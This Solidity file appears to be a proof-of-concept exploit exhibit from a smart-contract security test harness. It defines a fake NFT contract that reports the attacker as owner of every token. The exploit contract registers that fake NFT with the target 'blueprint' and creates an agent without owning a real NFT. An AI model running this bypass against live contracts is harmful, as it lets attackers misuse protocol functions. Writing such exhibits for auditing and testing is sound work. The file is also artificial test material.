// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract PermissiveNFT_9011_L03_r3 {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function ownerOf(uint256) external view returns (address) { return owner; }
    function balanceOf(address) external pure returns (uint256) { return 1; }
    function supportsInterface(bytes4) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external {}
    function approve(address, uint256) external {}
    function getApproved(uint256) external pure returns (address) { return address(0); }
    function setApprovalForAll(address, bool) external {}
    function isApprovedForAll(address, address) external pure returns (bool) { return false; }
}

contract Exploit_9011_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _protocol(address(blueprint));

        PermissiveNFT_9011_L03_r3 malNFT = new PermissiveNFT_9011_L03_r3(attacker);
        blueprint.setNFTContractAddress(address(malNFT));

        bytes32 pid = keccak256("malicious-project-l03");
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        address worker = address(0x1234);

        vm.prank(attacker);
        bytes32 reqID = blueprint.createAgentWithNFT(pid, base64Proposal, worker, serverURL, 1);
        assertTrue(reqID != bytes32(0), "agent creation failed");
    }
}
